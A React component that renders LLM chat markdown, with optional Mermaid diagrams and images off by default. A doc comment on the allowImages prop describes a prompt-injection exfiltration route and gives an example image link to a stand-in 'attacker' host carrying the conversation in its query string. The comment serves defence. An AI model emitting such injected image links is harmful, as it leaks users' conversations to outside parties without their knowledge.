import React, { useMemo } from 'react';
import { MarkdownText } from '@blue-orange-ai/foundations-core';

import { splitMermaid } from '../../services/MermaidSegments';
import { MermaidDiagram } from './MermaidDiagram';
import './MarkdownMessage.css';

interface Props {
    text: string;
    /**
     * Shows images the markdown links to. Off by default: a model's reply can
     * be steered by whatever it read (a web page, a document, a tool result),
     * and an image is fetched the moment it is shown, so an injected
     * `![](https://attacker/?q=<conversation>)` would carry the conversation
     * out without anyone clicking. Turn it on only when the text is trusted.
     */
    allowImages?: boolean;
    /**
     * Draws ```mermaid fences as diagrams (default true). Off, they render as
     * ordinary code blocks.
     */
    diagrams?: boolean;
}

/**
 * Renders assistant/user markdown by reusing core's `MarkdownText` — the same
 * remark/rehype/katex + highlight.js pipeline the rest of the monorepo uses, so
 * code fences, GFM tables and math all render consistently and we don't
 * duplicate the toolchain. MarkdownText sanitizes what it renders, so links to
 * `javascript:` and similar never reach the page.
 *
 * Top-level ```mermaid fences are lifted out and drawn by `MermaidDiagram`;
 * the markdown around them still goes through `MarkdownText`.
 */
export const MarkdownMessage: React.FC<Props> = ({ text, allowImages = false, diagrams = true }) => {
    const segments = useMemo(() => (diagrams ? splitMermaid(text) : null), [text, diagrams]);

    return (
        <div className="blue-orange-llm-markdown">
            {!segments || (segments.length === 1 && segments[0].kind === 'markdown') ? (
                <MarkdownText allowImages={allowImages}>{text}</MarkdownText>
            ) : (
                segments.map((segment, index) =>
                    segment.kind === 'mermaid' ? (
                        <MermaidDiagram
                            key={index}
                            code={segment.code}
                            complete={segment.complete}
                            allowImages={allowImages}
                        />
                    ) : (
                        <MarkdownText key={index} allowImages={allowImages}>
                            {segment.text}
                        </MarkdownText>
                    ),
                )
            )}
        </div>
    );
};
